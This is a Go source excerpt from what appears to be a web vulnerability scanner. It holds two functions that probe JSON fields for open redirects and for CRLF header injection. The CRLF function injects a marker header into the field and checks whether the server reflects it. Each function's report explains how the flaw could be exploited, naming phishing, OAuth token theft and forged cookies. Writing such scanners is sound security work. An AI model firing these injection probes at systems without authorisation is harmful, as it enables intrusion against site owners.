func testOpenRedirectJSON(ctx context.Context, client *http.Client, fullURL, method string, baseline map[string]string, name string, onAttempt func(string)) *Finding {
	targetHost := ""
	if pu, err := url.Parse(fullURL); err == nil {
		targetHost = pu.Hostname()
	}
	send := func(payload string) (*http.Response, string, error) {
		return sendJSONBody(ctx, client, fullURL, method, baseline, name, payload)
	}
	return tryRedirectPayloads(ctx, send, targetHost, "trying open-redirect payload in JSON field "+name+" at "+fullURL, onAttempt,
		func(payload, label string, status int, loc, rawReq string) *Finding {
			return &Finding{
				Title:    "Open redirect via JSON field \"" + name + "\" (" + label + ")",
				Severity: SeverityMedium, Exploited: true,
				Description: fmt.Sprintf("Submitting JSON field %q (method %s, technique: %s) to %s with payload %q produced "+
					"an HTTP %d response with Location: %s -- the server sent the browser to an attacker-controlled host "+
					"without properly validating that the redirect target stays on this site. This can be used to make a "+
					"malicious link that starts on this trusted domain (useful for phishing, OAuth/SSO token theft via a "+
					"redirect_uri, or bypassing link-scanning filters that only check the first hostname).",
					name, method, label, fullURL, payload, status, loc),
				Evidence: fmt.Sprintf("%s=%s -> HTTP %d, Location: %s", name, payload, status, loc),
				URL:      fullURL, RawRequest: rawReq,
			}
		})
}

// testCRLFInjectionJSON is testCRLFInjectionForm's JSON-body sibling --
// see TestAPIEndpoint's own doc comment for why no raw-byte-insertion
// trick is needed here: a literal CR/LF in the Go string value is
// encoded correctly by json.Marshal itself.
func testCRLFInjectionJSON(ctx context.Context, client *http.Client, fullURL, method string, baseline map[string]string, name string, onAttempt func(string)) *Finding {
	marker := randomMarker()
	const injectedHeaderName = "X-Bbtool-Crlf-Test"
	payload := "/\r\n" + injectedHeaderName + ": " + marker

	if onAttempt != nil {
		onAttempt("trying CRLF-injection payload in JSON field " + name + " at " + fullURL)
	}
	resp, rawReq, err := sendJSONBody(ctx, client, fullURL, method, baseline, name, payload)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()

	got := resp.Header.Get(injectedHeaderName)
	if got != marker {
		return nil
	}
	return &Finding{
		Title:    "CRLF injection / HTTP response splitting via JSON field \"" + name + "\"",
		Severity: SeverityHigh, Exploited: true,
		Description: fmt.Sprintf("Submitting JSON field %q (method %s) to %s with a value containing a CR/LF sequence "+
			"followed by a fake header (%s: %s) caused Go's own HTTP client to parse that fake header out as a genuine, "+
			"separate response header -- the server decodes the field and writes it into its own response header block "+
			"without stripping newline characters. This can be used to inject arbitrary headers (e.g. a forged "+
			"Set-Cookie) or, on servers that reuse the connection, split the response into two.",
			name, method, fullURL, injectedHeaderName, marker),
		Evidence: fmt.Sprintf("Response header %s: %s (parsed as a genuine, separate header by the HTTP client)", injectedHeaderName, got),
		URL:      fullURL, RawRequest: rawReq,
	}
}
